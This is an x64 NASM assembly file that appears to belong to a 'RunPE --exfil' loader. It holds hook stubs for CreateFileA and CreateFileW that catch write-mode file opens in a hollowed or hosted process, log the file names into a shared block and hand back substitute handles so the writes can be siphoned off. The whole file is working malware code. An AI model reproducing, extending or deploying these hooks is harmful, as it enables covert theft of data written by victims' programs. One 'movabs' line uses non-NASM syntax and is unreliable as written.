; exfil_hook.asm — CreateFileA / CreateFileW IAT proxy stubs for RunPE --exfil
; nasm -f bin exfil_hook.asm -o hook_a.bin  (and -DHOOK_WIDE -o hook_w.bin)
BITS 64
%define P_NEXT   0
%define P_MAX    4
%define P_ORIGA  8
%define P_ORIGW  16
%define P_WHR    24
%define P_SLOTS  56
%define SLOT_SIZE 128

%ifdef HOOK_WIDE
    %define ORIG_OFF P_ORIGW
%else
    %define ORIG_OFF P_ORIGA
%endif

start:
    test rcx, rcx
    jz passthrough
    mov eax, edx
    and eax, 0x40000000          ; GENERIC_WRITE
    test eax, eax
    jz passthrough

%ifdef HOOK_WIDE
    cmp word [rcx], 0x5C         ; L'\\' -> skip pipe/device/UNC
    je passthrough
    cmp word [rcx], 'N'          ; L'N'
    jne do_hook
    cmp word [rcx+2], 'U'        ; L'U'
    jne do_hook
    cmp word [rcx+4], 'L'        ; L'L'
    je passthrough
%else
    cmp byte [rcx], 0x5C
    je passthrough
    cmp byte [rcx], 'N'
    jne do_hook
    cmp byte [rcx+1], 'U'
    jne do_hook
    cmp byte [rcx+2], 'L'
    je passthrough
%endif

do_hook:
    mov r11, 0x1122334455667788  ; PARAM_MARK (patched by C)
    mov eax, [r11 + P_NEXT]
    cmp eax, [r11 + P_MAX]
    jae passthrough
    mov edx, eax
    inc dword [r11 + P_NEXT]
    mov r8d, edx                 ; r8d = slot index i

    mov r10, rdx
    shl r10, 7                   ; i * SLOT_SIZE (128)
    add r10, r11
    mov dword [r10 + P_SLOTS], 1
    lea r10, [r10 + P_SLOTS + 8] ; dst = slot.name

    xor eax, eax
copy_loop:
    cmp eax, 118
    jae copy_done
%ifdef HOOK_WIDE
    mov dl, [rcx + rax*2]
%else
    mov dl, [rcx + rax]
%endif
    mov [r10 + rax], dl
    test dl, dl
    jz copy_done
    inc eax
    jmp copy_loop
copy_done:
    mov byte [r10 + rax], 0

    mov rax, [r11 + r8*8 + P_WHR]
    ret

passthrough:
    movabs r11, 0x1122334455667788
    mov rax, [r11 + ORIG_OFF]
    jmp rax
